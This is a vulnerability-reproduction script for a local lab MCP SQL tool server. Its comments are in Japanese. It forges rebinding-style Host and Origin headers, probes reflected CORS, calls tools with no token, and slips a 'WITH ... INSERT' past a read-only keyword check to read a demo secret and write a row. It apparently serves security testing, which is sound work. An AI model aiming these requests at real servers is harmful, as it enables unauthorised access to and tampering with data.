#!/usr/bin/env bash
# 脆弱な main ブランチで、4つの観点の欠陥が実際に起きることを確かめる（127.0.0.1 の演習環境専用）。
#
# 実際の DNS の向け直しやブラウザは使わない。127.0.0.1 へ接続したまま Host と Origin の組を指定して、
# 「DNS リバインディングのあとにブラウザが送るのと同じ形の要求」を作る（攻撃者の名前は予約済みの .test / .example だけ）。
# すべての段が再現できれば 0、どれかが遮断されていれば 1 で終わる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-48400}"
TOKEN="${LAB_MCP_TOKEN:-lab-demo-token-change-me}"
RUN_ID="$(date +%s)-${RANDOM}"
export PORT TOKEN RUN_ID

for cmd in curl python3; do
  if ! command -v "$cmd" >/dev/null 2>&1; then
    echo "ERROR: required command not found: ${cmd}" >&2
    exit 1
  fi
done

echo "=== [0] Waiting for service readiness (http://127.0.0.1:${PORT}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "http://127.0.0.1:${PORT}/ready" 2>/dev/null || true)"
  if [[ -n "$resp" ]]; then
    state="$(printf '%s' "$resp" | python3 -c 'import sys,json
try:
    d = json.load(sys.stdin)
except ValueError:
    print("other"); sys.exit(0)
if not isinstance(d, dict) or d.get("service") != "jusnity-sql-tool-lab":
    print("other")
elif d.get("seed") == "sql-tool-v1":
    print("ready")
else:
    print("waiting")' 2>/dev/null || echo other)"
    if [[ "$state" == "ready" ]]; then
      ready_ok=1
      break
    fi
    if [[ "$state" == "other" ]]; then
      echo "ERROR: port ${PORT} answered, but it is not this lab's service (another service on this port?). Set LAB_PORT or stop the other service." >&2
      exit 1
    fi
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: lab service did not become ready on port ${PORT}. Run 'docker compose up -d --build' first." >&2
  exit 1
fi
echo "  ready"

python3 - <<'PY'
import http.client
import json
import os
import sys

PORT = int(os.environ["PORT"])
TOKEN = os.environ["TOKEN"]
RUN_ID = os.environ["RUN_ID"]
SECRET = "DEMO-SECRET-LAB-4821"
REBIND_HOST = f"rebind.attacker.test:{PORT}"
REBIND_ORIGIN = f"http://rebind.attacker.test:{PORT}"
blocked = []


def call(method, path, host=None, origin=None, token=None, payload=None, extra=None):
    conn = http.client.HTTPConnection("127.0.0.1", PORT, timeout=5)
    headers = {"Host": host or f"127.0.0.1:{PORT}"}
    if origin is not None:
        headers["Origin"] = origin
    if token is not None:
        headers["Authorization"] = f"Bearer {token}"
    body = None
    if payload is not None:
        body = json.dumps(payload).encode("utf-8")
        headers["Content-Type"] = "application/json"
    headers.update(extra or {})
    try:
        conn.request(method, path, body=body, headers=headers)
        r = conn.getresponse()
        raw = r.read().decode("utf-8", "replace")
        hdrs = {k.lower(): v for k, v in r.getheaders()}
        return r.status, raw, hdrs
    except OSError as e:
        print(f"ERROR: connection failed: {e}", file=sys.stderr)
        sys.exit(1)
    finally:
        conn.close()


def tool_call(name, arguments, rid=1):
    return {"jsonrpc": "2.0", "id": rid, "method": "tools/call", "params": {"name": name, "arguments": arguments}}


def result_text(raw):
    try:
        d = json.loads(raw)
    except ValueError:
        return None, None
    res = d.get("result") if isinstance(d, dict) else None
    if not isinstance(res, dict):
        return None, d
    texts = [c.get("text", "") for c in res.get("content", []) if isinstance(c, dict)]
    return ("\n".join(texts), res.get("isError", False)), d


def note_blocked(step, msg):
    print(f"BLOCKED [{step}]: {msg}")
    blocked.append(step)


SECRET_SQL = {"sql": "SELECT label, secret_value FROM demo_secrets"}

print("=== [1] Layer 1-3: rebound request shape (Host and Origin are both the attacker name, no token) ===")
st, raw, h = call("POST", "/mcp", host=REBIND_HOST, origin=REBIND_ORIGIN, payload=tool_call("execute_sql", SECRET_SQL))
if st == 200 and SECRET in raw:
    print(f"REPRODUCED: Host={REBIND_HOST} / Origin={REBIND_ORIGIN} passed the equality check and tools/call returned the demo secret (HTTP {st})")
    acao, acac = h.get("access-control-allow-origin"), h.get("access-control-allow-credentials")
    if acao == REBIND_ORIGIN:
        print(f"REPRODUCED: the attacker origin was reflected (Access-Control-Allow-Origin: {acao}, Allow-Credentials: {acac}), so page JavaScript could read the response")
    else:
        note_blocked("1-reflect", f"attacker origin was not reflected (Access-Control-Allow-Origin: {acao})")
else:
    note_blocked("1", f"rebound request was refused or returned no secret (HTTP {st})")

print("=== [2] Layer 1: rebound host without Origin (same-origin POST shape) is not checked at all ===")
st, raw, h = call("POST", "/mcp", host=REBIND_HOST, payload=tool_call("execute_sql", SECRET_SQL))
if st == 200 and SECRET in raw:
    print(f"REPRODUCED: Host={REBIND_HOST} with no Origin reached tools/call and returned the demo secret (HTTP {st})")
else:
    note_blocked("2", f"rebound host without Origin was refused (HTTP {st})")

print("=== [3] Layer 2: any origin is reflected into Access-Control-Allow-Origin (preflight from a loopback host) ===")
untrusted = "http://untrusted.example"
st, raw, h = call("OPTIONS", "/mcp", origin=untrusted, extra={
    "Access-Control-Request-Method": "POST", "Access-Control-Request-Headers": "content-type"})
acao = h.get("access-control-allow-origin")
if 200 <= st < 300 and acao == untrusted:
    print(f"REPRODUCED: preflight from {untrusted} got Access-Control-Allow-Origin: {acao} and Allow-Credentials: {h.get('access-control-allow-credentials')}")
else:
    note_blocked("3", f"untrusted origin was not reflected (HTTP {st}, Access-Control-Allow-Origin: {acao})")

print("=== [4] Layer 3: /mcp accepts tool calls with no token ===")
st, raw, h = call("POST", "/mcp", payload={"jsonrpc": "2.0", "id": 4, "method": "tools/list"})
if st == 200 and "execute_sql" in raw:
    st2, raw2, _ = call("POST", "/mcp", payload=tool_call("execute_sql", SECRET_SQL))
    if st2 == 200 and SECRET in raw2:
        print("REPRODUCED: tools/list and tools/call (execute_sql) succeeded without any Authorization header")
    else:
        note_blocked("4", f"tools/call without a token was refused (HTTP {st2})")
else:
    note_blocked("4", f"tools/list without a token was refused (HTTP {st})")

print("=== [5] Layer 4: execute_sql is configured read-only, but a write still reaches the database ===")
st, raw, _ = call("POST", "/mcp", token=TOKEN, payload=tool_call(
    "execute_sql", {"sql": "INSERT INTO lab_orders (customer_id, item, amount) VALUES (1, 'plain-insert', 1)"}))
txt, _ = result_text(raw)
if st == 200 and txt and txt[1]:
    print(f"  plain INSERT is refused by the read-only setting: {txt[0][:90]}")
tag = f"repro-{RUN_ID}"
write_sql = (f"WITH run AS (SELECT '{tag}' AS tag) "
             "INSERT INTO lab_orders (customer_id, item, amount) SELECT 1, tag, 1 FROM run")
st, raw, _ = call("POST", "/mcp", token=TOKEN, payload=tool_call("execute_sql", {"sql": write_sql}))
st2, raw2, _ = call("POST", "/mcp", token=TOKEN, payload=tool_call(
    "execute_sql", {"sql": f"SELECT count(*) AS n FROM lab_orders WHERE item = '{tag}'"}))
txt2, _ = result_text(raw2)
if st == 200 and st2 == 200 and txt2 and not txt2[1] and '"n": 1' in txt2[0]:
    print(f"REPRODUCED: 'WITH ... INSERT' passed the first-keyword check and wrote a row ({tag}) through the read-only tool")
else:
    note_blocked("5", f"write through the read-only tool did not reach the database (HTTP {st}/{st2})")

if blocked:
    print(f"RESULT: {len(blocked)} step(s) blocked: {', '.join(blocked)} (the vulnerable behavior is not reproduced)")
    sys.exit(1)
print("ALL VULNERABILITY REPRODUCTION CHECKS PASSED")
PY
